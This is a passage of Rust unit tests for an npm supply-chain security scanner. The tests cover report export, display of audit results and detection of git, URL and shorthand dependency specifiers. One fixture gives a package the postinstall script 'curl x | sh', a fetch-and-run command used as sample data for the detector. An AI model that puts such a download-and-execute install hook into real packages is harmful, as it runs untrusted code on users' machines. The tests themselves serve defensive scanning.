        s.export_transitive_to_markdown(&result, md_path.to_str().unwrap())
            .unwrap();
        let md = fs::read_to_string(&md_path).unwrap();
        assert!(md.contains("# FNPM Security Scan Report"));
        assert!(md.contains("## High & Critical Risk Packages"));
        assert!(md.contains("### bad-pkg (Risk: High)"));
        assert!(md.contains("## Medium Risk Packages"));
        assert!(md.contains("## Low Risk Packages With Findings"));
    }

    #[test]
    fn display_functions_smoke() {
        let s = scanner();
        let result = sample_transitive_result();

        let mut audit = empty_audit("display-pkg");
        audit.has_scripts = true;
        audit.postinstall = Some("curl x | sh".to_string());
        audit
            .suspicious_patterns
            .push("curl: Downloads files from internet".to_string());
        audit
            .source_code_issues
            .push(issue(IssueSeverity::Critical));
        audit.source_code_issues.push(issue(IssueSeverity::Warning));
        audit.behavioral_chains.push(chain(80));
        audit.risk_level = RiskLevel::Critical;
        audit.risk_score = 120;

        s.display_audit_report(&audit);
        s.display_audit_report_with_options(&audit, true);
        s.display_audit_report_with_options(&empty_audit("safe-pkg"), false);
        s.display_transitive_summary(&result);
        s.display_transitive_summary_with_options(&result, true);
        s.display_main_package_from_transitive(&result, "bad-pkg", true);
        s.display_main_package_from_transitive(&result, "missing-pkg", false);
        print_protections_banner(60, true, &["esbuild".to_string()]);
        print_protections_banner(0, false, &[]);
    }

    #[test]
    fn exotic_specifier_classification() {
        assert!(!is_exotic_specifier("^1.2.3"));
        assert!(!is_exotic_specifier("~0.4.0"));
        assert!(!is_exotic_specifier("latest"));
        assert!(!is_exotic_specifier(""));
        assert!(!is_exotic_specifier("./local-pkg"));
        assert!(!is_exotic_specifier("../sibling-pkg"));
        assert!(!is_exotic_specifier("@scope/name"));

        assert!(is_exotic_specifier("git+https://github.com/u/r.git"));
        assert!(is_exotic_specifier("git@github.com:u/r.git"));
        assert!(is_exotic_specifier("github:user/repo"));
        assert!(is_exotic_specifier("https://example.com/pkg.tgz"));
        assert!(is_exotic_specifier("file:../local"));
        assert!(is_exotic_specifier("user/repo"));
    }

    #[test]
    fn exotic_subdeps_scan_finds_violations() {
        let tmp = TempDir::new().unwrap();
        let pkg = tmp.path().join("package.json");
        fs::write(
            &pkg,
            r#"{
                "dependencies": { "good": "^1.0.0", "sketchy": "git+https://x.com/r.git" },
                "devDependencies": { "shorthand": "user/repo" },
                "optionalDependencies": { "fine": "2.0.0" }
            }"#,
        )
        .unwrap();

        let violations = check_exotic_subdeps(&pkg).unwrap();
        assert_eq!(violations.len(), 2);
        let names: Vec<&str> = violations.iter().map(|v| v.package.as_str()).collect();
        assert!(names.contains(&"sketchy"));
        assert!(names.contains(&"shorthand"));
    }

    #[test]
    fn exotic_subdeps_missing_file_is_clean() {
        let violations = check_exotic_subdeps(Path::new("/nonexistent/package.json")).unwrap();
        assert!(violations.is_empty());
    }
}
